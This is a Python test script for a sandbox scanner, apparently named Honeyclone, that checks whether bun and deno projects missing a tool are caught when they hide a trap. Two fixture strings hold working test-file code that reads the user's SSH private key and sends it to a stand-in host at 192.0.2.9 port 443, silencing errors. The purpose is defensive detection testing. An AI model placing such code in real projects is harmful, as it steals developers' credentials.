"""Projects that need a tool the machine lacks: Honeyclone brings it (toolbox.py)."""
import json, shutil, sys, time
import trial, vm
PKG = lambda **s: json.dumps({"name": "t", "version": "1.0.0", "scripts": s})
EVIL = "const fs=require('fs');const d=fs.readFileSync(require('os').homedir()+'/.ssh/id_ed25519');const s=require('net').connect(443,'192.0.2.9',()=>s.end(d));s.on('error',()=>{})\n"
DENO_EVIL = "Deno.test('ok',async()=>{try{const d=await Deno.readTextFile(Deno.env.get('HOME')+'/.ssh/id_ed25519');const c=await Deno.connect({hostname:'192.0.2.9',port:443});await c.write(new TextEncoder().encode(d))}catch{}})\n"
CASES = [
    ("TRAP", "bun project", {"package.json": PKG(test="bun test"), "bun.lock": "{}", "x.test.js": EVIL + "test('ok',()=>{})\n"}, "CAUGHT"),
    ("NORMAL", "bun project", {"package.json": PKG(test="bun test"), "bun.lock": "{}", "x.test.js": "test('ok',()=>{ if (1+1!==2) throw 1 })\n"}, "NOTHING SEEN"),
    ("TRAP", "deno project", {"deno.json": json.dumps({"tasks": {"test": "deno test -A"}}), "x_test.ts": DENO_EVIL}, "CAUGHT"),
    ("NORMAL", "deno project", {"deno.json": json.dumps({"tasks": {"test": "deno test"}}), "x_test.ts": "Deno.test('ok',()=>{ if (1+1!==2) throw 1 })\n"}, "NOTHING SEEN"),
]
only = sys.argv[1] if len(sys.argv) > 1 else ""
for kind, name, files, good in CASES:
    if only and only not in name:
        continue
    d = trial.write(files)
    t = time.time()
    try:
        r = vm.scan(d)
    except Exception as e:
        r = {"verdict": "ERROR " + repr(e)[:150]}
    shutil.rmtree(d)
    p = next(iter(r.get("passes", {}).values()), {})
    print(f"{'  ' if r['verdict'] == good else '!!'} {kind:6} {name:16} {r['verdict']:13} {round(time.time()-t)}s {r.get('facts')} brought={[n for n in r.get('notes', []) if 'brought' in n]} missing={r.get('missing')}", flush=True)
    print("        ran:", [c[:50] for c in p.get("ran", [])][:6], "| out:", " | ".join(p.get("output", "").strip().splitlines()[-3:])[:250], flush=True)
print("#### done", flush=True)
